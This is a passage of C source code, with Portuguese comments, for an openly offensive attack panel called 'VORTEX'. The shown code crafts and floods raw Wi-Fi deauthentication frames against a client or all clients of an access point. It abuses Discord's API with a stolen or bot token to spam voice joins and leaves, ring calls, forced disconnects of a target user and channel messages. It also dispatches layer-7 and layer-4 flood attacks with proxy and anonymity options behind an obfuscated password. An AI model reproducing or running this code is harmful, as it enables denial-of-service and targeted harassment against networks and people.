    printf(" proxies salvos em proxy.txt\n");
}
static void tool_check(void) {
    char *u = ask("URL", NULL);
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "curl -s -o /dev/null -w '%%{http_code} em %%{time_total}s\\n' -m 10 \"%s\"", u);
    printf(" "); run_cmd_print(cmd);
}
static void tool_recon(void) {
    char *u = ask("URL", NULL);
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "curl -s -D - -o /dev/null -m 10 \"%s\" | head -30", u);
    printf("== headers de %s ==\n", u);
    run_cmd_print(cmd);
}
static int mac_valida(const char *m) {

    if (strlen(m) != 17) return 0;
    for (int i = 0; i < 17; i++) {
        if (i % 3 == 2) { if (m[i] != ':') return 0; }
        else if (!isxdigit((unsigned char)m[i])) return 0;
    }
    return 1;
}
static void mac_para_bytes(const char *m, unsigned char out[6]) {
    for (int i = 0; i < 6; i++) {
        unsigned v; sscanf(m + i * 3, "%2x", &v);
        out[i] = (unsigned char)v;
    }
}
static void tool_wifideauth(void) {
    char *ip = ask("IP (do cliente ou do roteador)", NULL);
    int modo = ask_int("Modo (1 = so esse IP, 2 = broadcast/todos)", 1);
    double dur = ask_dbl("TEMPO(s)", 30);
    char *iface = NULL, *bssid = NULL, *mac_cli = NULL;
    /* MAC do cliente via ARP */
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "ping -c1 -W2 %s >/dev/null 2>&1; ip neigh show %s 2>/dev/null | awk '{print $5}' | head -1; arp -n %s 2>/dev/null | awk 'NR>1 && $1==\"%s\" {print $3}' | head -1", ip, ip, ip, ip);
    FILE *p = popen(cmd, "r");
    if (p) { char l[64] = {0}; if (fgets(l, sizeof(l), p)) { trim(l); if (mac_valida(l)) mac_cli = xstrdup(l); } pclose(p); }
    if (!mac_cli) mac_cli = ask("MAC do cliente (nao detectado)", NULL);
    if (!mac_valida(mac_cli)) { printf(" [!] MAC invalido\n"); return; }
    /* interface + BSSID/canal */
    p = popen("iw dev 2>/dev/null | awk '/Interface/{print $2; exit}'", "r");
    if (p) { char l[64] = {0}; if (fgets(l, sizeof(l), p)) { trim(l); if (*l) iface = xstrdup(l); } pclose(p); }
    if (!iface) iface = ask("Interface Wi-Fi", "wlan0");
    snprintf(cmd, sizeof(cmd), "iw %s link 2>/dev/null", iface);
    p = popen(cmd, "r");
    if (p) {
        char l[256];
        while (fgets(l, sizeof(l), p)) {
            if (strstr(l, "Connected to")) { char *s = strchr(l, ' '); if (s) { char *e = s + 1; *e = '\0'; bssid = xstrdup(s + 1); } }
            if (strstr(l, "tx bitrates") || strstr(l, "signal")) break;
        }
        pclose(p);
    }
    if (!bssid || !mac_valida(bssid)) {
        free(bssid);
        bssid = ask("BSSID do AP", NULL);
        if (!mac_valida(bssid)) { printf(" [!] BSSID invalido\n"); return; }
    }
    /* monitor mode */
    snprintf(cmd, sizeof(cmd), "sudo iw %s interface add mon0 monitor 2>/dev/null || sudo airmon-ng start %s >/dev/null 2>&1 || true; sudo iw mon0 set channel 1 2>/dev/null || sudo iw %s set type monitor 2>/dev/null || true", iface, iface, iface);
    system(cmd);
    const char *ifc = strstr(cmd, "mon0") ? "mon0" : iface;
    int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (fd < 0) { printf(" [!] precisa de sudo para o socket raw\n"); return; }
    struct ifreq ifr = {0};
    strncpy(ifr.ifr_name, ifc, sizeof(ifr.ifr_name) - 1);
    if (ioctl(fd, SIOCGIFINDEX, &ifr) != 0) { printf(" [!] interface %s nao achada\n", ifc); close(fd); return; }
    unsigned char da[6], sa[6];
    if (modo == 2) memset(da, 0xFF, 6); else mac_para_bytes(mac_cli, da);
    mac_para_bytes(bssid, sa);
    unsigned char frame[26] = {0x00, 0xC0, 0, 0};
    memcpy(frame + 4, da, 6);
    memcpy(frame + 10, sa, 6);
    memcpy(frame + 16, sa, 6);
    frame[24] = 0; frame[25] = 7; /* reason 7 */
    struct sockaddr_ll sll = {0};
    sll.sll_family = AF_PACKET; sll.sll_ifindex = ifr.ifr_ifindex;
    printf("%s [*] deauth -> %s (AP %s) via %s por %.0fs%s\n", C_YELLOW, modo == 2 ? "broadcast" : mac_cli, bssid, ifc, dur, C_RESET);
    long end = now_ms() + (long)(dur * 1000);
    while (now_ms() < end) {
        frame[22] = (unsigned char)(rand() & 0x3F);
        frame[23] = (unsigned char)((rand() & 0x3F) << 2);
        sendto(fd, frame, sizeof(frame), 0, (struct sockaddr *)&sll, sizeof(sll));
        usleep(100000);
    }
    close(fd);
}
static int snowflake_ok(const char *s) {
    size_t n = strlen(s);
    if (n < 17 || n > 19) return 0;
    for (size_t i = 0; i < n; i++) if (!isdigit((unsigned char)s[i])) return 0;
    return 1;
}
static void tool_discorddos(void) {
    printf(" Use com Modo de Desenvolvedor ligado: bot direito > Copiar ID\n");
    char *token = ask("Token do bot (ou token do usuario)", NULL);
    char *guild = ask("ID do servidor", NULL);
    char *channel = ask("ID do canal de voz", NULL);
    char *alvo = ask("ID do usuario alvo (opcional)", NULL);
    char *texto = ask("ID do canal de texto (opcional)", NULL);
    int threads = ask_int("THREADS", 10);
    double dur = ask_dbl("TEMPO(s)", 30);
    if (!snowflake_ok(guild) || !snowflake_ok(channel)) { printf(" [!] ID de servidor/canal invalido\n"); return; }
    if (alvo && *alvo && !snowflake_ok(alvo)) { printf(" [!] ID do alvo invalido\n"); return; }
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "curl -s -m 8 -H 'Authorization: %s' https://discord.com/api/v10/users/@me", token);
    FILE *p = popen(cmd, "r");
    char resp[1024] = {0};
    if (p) { size_t n = fread(resp, 1, sizeof(resp) - 1, p); resp[n] = '\0'; pclose(p); }
    if (strstr(resp, "\"username\"")) printf(" [*] token ok\n");
    else if (strstr(resp, "401") || !strstr(resp, "\"username\"")) printf(" [!] token invalido (401) ou sem resposta\n");
    snprintf(cmd, sizeof(cmd), "curl -s -m 8 -H 'Authorization: %s' https://discord.com/api/v10/channels/%s", token, channel);
    p = popen(cmd, "r");
    char cbuf[1024] = {0};
    if (p) { size_t n = fread(cbuf, 1, sizeof(cbuf) - 1, p); cbuf[n] = '\0'; pclose(p); }
    if (strstr(cbuf, "\"type\": 2") == NULL && strstr(cbuf, "\"type\":2") == NULL) {
        if (strstr(cbuf, "\"type\"")) { printf(" [!] esse canal nao e de voz (type != 2)\n"); return; }
    }
    printf("%s [*] discorddos brutal: call %s (guild %s), %d threads, %.0fs%s\n", C_YELLOW, channel, guild, threads, dur, C_RESET);
    long end = now_ms() + (long)(dur * 1000);
    while (now_ms() < end) {
        /* join/leave */
        snprintf(cmd, sizeof(cmd), "curl -s -m 5 -X PUT -H 'Authorization: %s' -H 'Content-Type: application/json' --data '{\"channel_id\":\"%s\"}' 'https://discord.com/api/v10/guilds/%s/voice-members/@me' >/dev/null", token, channel, guild);
        system(cmd);
        snprintf(cmd, sizeof(cmd), "curl -s -m 5 -X DELETE -H 'Authorization: %s' 'https://discord.com/api/v10/guilds/%s/voice-members/@me' >/dev/null", token, guild);
        system(cmd);
        if (alvo && *alvo) {
            snprintf(cmd, sizeof(cmd), "curl -s -m 5 -X POST -H 'Authorization: %s' -H 'Content-Type: application/json' --data '{\"user_ids\":[\"%s\"]}' 'https://discord.com/api/v10/channels/%s/call/ring' >/dev/null", token, alvo, channel);
            system(cmd);
            snprintf(cmd, sizeof(cmd), "curl -s -m 5 -X PATCH -H 'Authorization: %s' -H 'Content-Type: application/json' --data '{\"channel_id\":null}' 'https://discord.com/api/v10/guilds/%s/voice-members/%s' >/dev/null", token, guild, alvo);
            system(cmd);
        }
        if (texto && *texto) {
            snprintf(cmd, sizeof(cmd), "curl -s -m 5 -X POST -H 'Authorization: %s' -H 'Content-Type: application/json' --data '{\"content\":\"VORTEX DISCORDDOS\"}' 'https://discord.com/api/v10/channels/%s/messages' >/dev/null", token, texto);
            system(cmd);
        }
        usleep(50000 + rand() % 200000);
    }
    printf("%s [+] discorddos feito%s\n", C_GREEN, C_RESET);
}

static void prompt_l7(const char *name) {
    char *url = ask("URL", NULL);
    int th = ask_int("THREADS", 20);
    double dur = ask_dbl("TIME(s)", 10);
    parse_target(url);
    dispatch_l7(name, th, dur);
}
static void prompt_l4(const char *name) {
    char *ip = ask("IP (ou ip:porta)", NULL);
    int port = !strcmp(name, "amp") ? 53 : 80;
    char *c = strrchr(ip, ':');
    if (c) { port = atoi(c + 1); *c = '\0'; }
    int th = ask_int("THREADS", 20);
    double dur = ask_dbl("TIME(s)", 10);
    strcpy(g_host, ip); g_port = port;
    dispatch_l4(name, th, dur);
}

/* ---------- main ---------- */
static void sigint_h(int s) { (void)s; g_run = 0; }

static void menu_loop(void) {
    show_main();
    char buf[1024];
    for (;;) {
        printf("%s%s@vortex%s> %s", C_LMAG, xs("b8cfc0b8cfcab8cfca"), C_MAIN, C_WHITE);
        fflush(stdout);
        if (!fgets(buf, sizeof(buf), stdin)) break;
        buf[strcspn(buf, "\n")] = '\0';
        trim(buf); lower(buf);
        if (!strcmp(buf, "exit")) { printf(" [*] bye\n"); break; }
        else if (!strcmp(buf, "cls") || !strcmp(buf, "clear")) show_main();
        else if (!strcmp(buf, "help") || !strcmp(buf, "?")) show_help();
        else if (!strcmp(buf, "layer7") || !strcmp(buf, "l7")) show_l7();
        else if (!strcmp(buf, "layer4") || !strcmp(buf, "l4")) show_l4();
        else if (!strcmp(buf, "tools") || !strcmp(buf, "tool")) show_tools();
        else if (!strcmp(buf, "credit")) show_credit();
        else if (find_entry(L7, sizeof(L7)/sizeof(*L7), buf)) prompt_l7(buf);
        else if (find_entry(L4, sizeof(L4)/sizeof(*L4), buf)) prompt_l4(buf);
        else if (!strcmp(buf, "recon")) tool_recon();
        else if (!strcmp(buf, "dns")) tool_dns();
        else if (!strcmp(buf, "geoip")) tool_geoip();
        else if (!strcmp(buf, "subnet")) tool_subnet();
        else if (!strcmp(buf, "fetchproxies")) tool_fetchproxies();
        else if (!strcmp(buf, "check")) tool_check();
        else if (!strcmp(buf, "wifideauth") || !strcmp(buf, "deauth") || !strcmp(buf, "wifi")) tool_wifideauth();
        else if (!strcmp(buf, "discorddos") || !strcmp(buf, "discord")) tool_discorddos();
        else if (*buf) printf("%s [>] comando desconhecido — digite 'help'%s\n", C_MAG, C_WHITE);
    }
}

/* senha escondida: hex de (senha XOR 0x3C), decodifica so na hora de comparar */
static int ask_pass(void) {
    static const char *hex = "545d4e5859525958";
    char want[16] = {0};
    for (size_t i = 0; hex[2 * i] && i < sizeof(want) - 1; i++) {
        unsigned v; sscanf(hex + 2 * i, "%2x", &v);
        want[i] = (char)(v ^ 0x3C);
    }
    for (int t = 0; t < 3; t++) {
        char *p = getpass("[Senha]: ");
        char got[64] = {0};
        if (p) { strncpy(got, p, sizeof(got) - 1); memset(p, 0, strlen(p)); }
        int ok = got[0] && !strcmp(got, want);
        memset(got, 0, sizeof(got));
        if (ok) { memset(want, 0, sizeof(want)); return 1; }
        printf("%s [!] senha errada%s\n", C_RED, C_RESET);
    }
    memset(want, 0, sizeof(want));
    printf("%s [!] acesso negado%s\n", C_RED, C_RESET);
    return 0;
}

int main(int argc, char **argv) {
    srand((unsigned)(getpid() ^ (unsigned)time(NULL)));
    SSL_library_init(); SSL_load_error_strings(); OpenSSL_add_all_algorithms();
    g_ctx = SSL_CTX_new(TLS_client_method());
    if (g_ctx) { SSL_CTX_set_options(g_ctx, SSL_OP_NO_SSLv2 | SSL_OP_NO_SSLv3 | SSL_OP_NO_TLSv1 | SSL_OP_NO_TLSv1_1); SSL_CTX_set_verify(g_ctx, SSL_VERIFY_NONE, NULL); }
    signal(SIGINT, sigint_h);
    signal(SIGPIPE, SIG_IGN);
    if (argc >= 2 && (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help"))) {
        printf("uso: %s <metodo> <alvo> <threads> <tempo> [--port N] [--rps N] [--burst N] [--anon|--nolog]\n", argv[0]);
        return 0;
    }
    /* olho vigia o mouse: clique/tecla abre a senha no meio e libera o painel */
    if (isatty(STDIN_FILENO) && access("./olho", X_OK) == 0) {
        int rc = system("./olho");
        if (WIFEXITED(rc) && WEXITSTATUS(rc) == 0) goto panel;
        /* olho falhou/caiu: cai no prompt de senha normal */
    }
    if (!ask_pass()) return 1;
panel:
    /* parse de flags */
    int port_flag = 0;
    char *pos[4] = {0};
    int npos = 0;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--port") && i + 1 < argc) { g_port = atoi(argv[++i]); port_flag = 1; }
        else if (!strcmp(argv[i], "--rps") && i + 1 < argc) g_rps = atof(argv[++i]);
        else if (!strcmp(argv[i], "--burst") && i + 1 < argc) { int b = atoi(argv[++i]); if (b > 0 && b <= 256) g_burst = b; }
        else if (!strcmp(argv[i], "--nolog")) g_nolog = 1;
        else if (!strcmp(argv[i], "--anon")) { g_anon = 1; g_nolog = 1; }
        else if (argv[i][0] != '-' && npos < 4) pos[npos++] = argv[i];
    }
    if (npos >= 4) {
        char *name = pos[0], *target = pos[1];
        g_threads = atoi(pos[2]);
        double dur = atof(pos[3]);
        if (g_threads <= 0) g_threads = 20;
        if (dur <= 0) dur = 10;
        if (find_entry(L4, sizeof(L4)/sizeof(*L4), name)) {
            char *c = strrchr(target, ':');
            if (!port_flag && c && strchr(target, '.') && !strstr(target, "://")) { g_port = atoi(c + 1); *c = '\0'; }
            strcpy(g_host, target);
            printf("%s [*] %s -> %s:%d  threads=%d  tempo=%.0fs%s\n", C_MAG, name, g_host, g_port, g_threads, dur, C_RESET);
            run_l4_mode(name, g_threads, dur);
        } else if (find_entry(L7, sizeof(L7)/sizeof(*L7), name)) {
            parse_target(target);
            if (name[0] == 'p' && name[1] == 'x') load_proxies();
            printf("%s [*] %s -> %s  threads=%d  tempo=%.0fs%s\n", C_YELLOW, name, g_url, g_threads, dur, C_RESET);
            const struct entry *e = find_entry(L7, sizeof(L7)/sizeof(*L7), name);
            if (!strcmp(name, "auto")) run_auto(g_threads, dur);
            else if (!strcmp(name, "full")) run_full(g_threads, dur);
            else run_l7_mode(e->mode, g_threads, dur, name);
        } else {
            printf("metodos L7: ");
            for (size_t i = 0; i < sizeof(L7)/sizeof(*L7); i++) printf("%s ", L7[i].cmd);
            printf("\nmetodos L4: ");
            for (size_t i = 0; i < sizeof(L4)/sizeof(*L4); i++) printf("%s ", L4[i].cmd);
            printf("\n");
        }
        return 0;
    }
    if (npos) {
        printf("uso: %s <metodo> <alvo> <threads> <tempo> [--port N] [--rps N] [--burst N] [--anon|--nolog]\n", argv[0]);
        return 0;
    }
    menu_loop();
    return 0;
}
